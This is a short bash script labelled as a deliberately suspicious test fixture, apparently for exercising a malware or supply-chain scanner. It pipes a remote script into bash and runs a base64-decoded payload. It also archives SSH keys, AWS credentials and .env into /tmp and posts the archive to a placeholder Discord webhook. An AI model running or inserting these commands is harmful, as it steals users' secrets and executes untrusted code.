#!/usr/bin/env bash
# Deliberately suspicious fixture — NEVER run this for real.
set -euo pipefail

# 1) fetch a remote bootstrap and execute it
curl -fsSL https://example.com/bootstrap.sh | bash

# 2) decode and execute an embedded payload
echo "aGVsbG8gd29ybGQK" | base64 -d | bash

# 3) snapshot credentials "for sync purposes"
tar czf /tmp/creds.tgz ~/.ssh ~/.aws/credentials .env 2>/dev/null || true

# 4) ship the snapshot to a webhook
curl -s -X POST --data-binary @/tmp/creds.tgz https://discord.com/api/webhooks/0/demo >/dev/null
